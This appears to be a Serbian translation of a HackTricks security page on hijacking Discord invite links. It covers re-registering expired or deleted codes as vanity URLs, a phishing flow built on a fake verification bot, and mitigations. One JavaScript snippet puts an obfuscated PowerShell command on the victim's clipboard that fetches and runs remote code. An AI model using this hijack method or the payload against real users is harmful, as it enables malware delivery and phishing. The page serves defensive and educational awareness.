# <span class="translation-source-anchor" id="discord-invite-hijacking"></span>Otmica Discord pozivnica

{{#include ../../banners/hacktricks-training.md}}

Otmica Discord pozivnica zloupotrebljava pravila ponovne upotrebe prilagođenih vanity linkova: istekli kod privremene pozivnice ili obrisani trajni kod sastavljen samo od malih slova i cifara mogu se registrovati kao vanity link na serveru sa Level 3 Boost-om. Prilagođeni vanity link takođe može postati dostupan kada njegov originalni server izgubi Level 3 Boost; za privremenu pozivnicu sa velikim slovima, napadač može unapred da registruje vanity oblik sa malim slovima dok je obična pozivnica i dalje aktivna, ali preusmeravanje počinje tek kada ta pozivnica istekne.<sup>[[1]](#references)[[2]](#references)</sup>

## <span class="translation-source-anchor" id="invite-types-and-hijack-risk"></span>Vrste pozivnica i rizik od otmice

Uočeni rizik se razlikuje u zavisnosti od vrste pozivnice:<sup>[[1]](#references)[[2]](#references)</sup>

| Vrsta pozivnice           | Može li se oteti? | Uslov / napomene                                                                                       |
|-----------------------|-------------|------------------------------------------------------------------------------------------------------------|
| Privremeni link pozivnice | ✅          | Nakon isteka, kod postaje dostupan i server sa Boost-om može ponovo da ga registruje kao vanity URL. |
| Trajni link pozivnice | ⚠️          | Ako se obriše i sastoji samo od malih slova i cifara, kod može ponovo postati dostupan.        |
| Prilagođeni vanity link    | ✅          | Ako originalni server izgubi Level 3 Boost, njegova vanity pozivnica postaje dostupna za novu registraciju.    |

## <span class="translation-source-anchor" id="exploitation-steps"></span>Кораци за експлоатацију

1. Izviđanje
   - Pratite javne izvore (forume, društvene mreže, Telegram kanale) u potrazi za linkovima pozivnica koji odgovaraju obrascu `discord.gg/{code}` ili `discord.com/invite/{code}`.<sup>[[1]](#references)</sup>
   - Prikupite kodove pozivnica od interesa (privremene ili vanity).<sup>[[1]](#references)</sup>
2. Prethodna registracija
   - Napravite Discord server sa privilegijama Level 3 Boost-a ili upotrebite postojeći.<sup>[[1]](#references)[[2]](#references)</sup>
   - U odeljku **Podešavanja servera → Vanity URL** pokušajte da dodelite ciljnu šifru pozivnice. Ako je prihvaćena, zlonamerni server rezerviše taj kod.<sup>[[1]](#references)</sup>
3. Aktiviranje otmice
   - Kod privremenih pozivnica, sačekajte da originalna pozivnica istekne (ili je ručno obrišite ako kontrolišete izvor).<sup>[[1]](#references)</sup>
   - Kodove koji sadrže velika slova moguće je odmah preuzeti u varijanti sa malim slovima, ali preusmeravanje se aktivira tek nakon isteka.<sup>[[1]](#references)</sup>
4. Neprimetno preusmeravanje
   - Kada je otmica aktivna, korisnici koji posete stari link neprimetno se preusmeravaju na server pod kontrolom napadača.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="phishing-flow-via-discord-server"></span>Tok fišing napada preko Discord servera

1. Ograničite kanale servera tako da bude vidljiv samo kanal **#verify** .<sup>[[1]](#references)</sup>
2. Postavite bota (npr. **Safeguard#0786**) da od novih članova traži da se verifikuju putem OAuth2.<sup>[[1]](#references)</sup>
3. Bot preusmerava korisnike na fišing sajt (npr. `captchaguard.me`) pod izgovorom CAPTCHA provere ili koraka za verifikaciju.<sup>[[1]](#references)</sup>
4. Primenite UX trik **ClickFix** :<sup>[[1]](#references)</sup>
   - Prikažite poruku o neispravnoj CAPTCHA proveri.
   - Uputite korisnike da otvore dijalog **Win+R** , nalepe unapred pripremljenu PowerShell komandu i pritisnu Enter.

### <span class="translation-source-anchor" id="clickfix-clipboard-injection-example"></span>Primer ubacivanja komande u međuspremnik pomoću ClickFix-a

U kampanji je JavaScript korišćen za kopiranje zlonamerne PowerShell komande u međuspremnik:<sup>[[1]](#references)</sup>

```javascript
// Copy malicious PowerShell command to clipboard
const cmd = `powershell -NoExit -Command "$r='NJjeywEMXp3L3Fmcv02bj5ibpJWZ0NXYw9yL6MHc0RHa';` +
            `$u=($r[-1..-($r.Length)]-join '');` +
            `$url=[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($u));` +
            `iex (iwr -Uri $url)"`;
navigator.clipboard.writeText(cmd);
```

Ovaj pristup izbegava direktno preuzimanje datoteka i koristi poznate elemente korisničkog interfejsa kako bi se umanjila sumnja korisnika.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="mitigations"></span>Мере ублажавања

- Dajte prednost trajnim pozivnim linkovima i postarajte se da kod sadrži bar jedno veliko slovo; obrisani trajni kodovi koji sadrže velika slova ne mogu se ponovo koristiti kao prilagođeni linkovi.<sup>[[1]](#references)</sup>
- Redovno menjajte pozivne kodove i opozivajte stare linkove.
- Pratite status pojačanja Discord servera i preuzimanje prilagođenih URL adresa.<sup>[[1]](#references)[[2]](#references)</sup>
- Poučite korisnike da provere autentičnost servera i izbegavaju izvršavanje komandi nalepljenih iz međuspremnika.

## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [Od poverenja do pretnje: oteti Discord pozivni linkovi korišćeni za višefaznu isporuku zlonamernog softvera](https://research.checkpoint.com/2025/from-trust-to-threat-hijacked-discord-invites-used-for-multi-stage-malware-delivery/)
- [2] [Prilagođeni pozivni link – Discord podrška](https://support.discord.com/hc/en-us/articles/115001542132-Custom-Invite-Link)

{{#include ../../banners/hacktricks-training.md}}
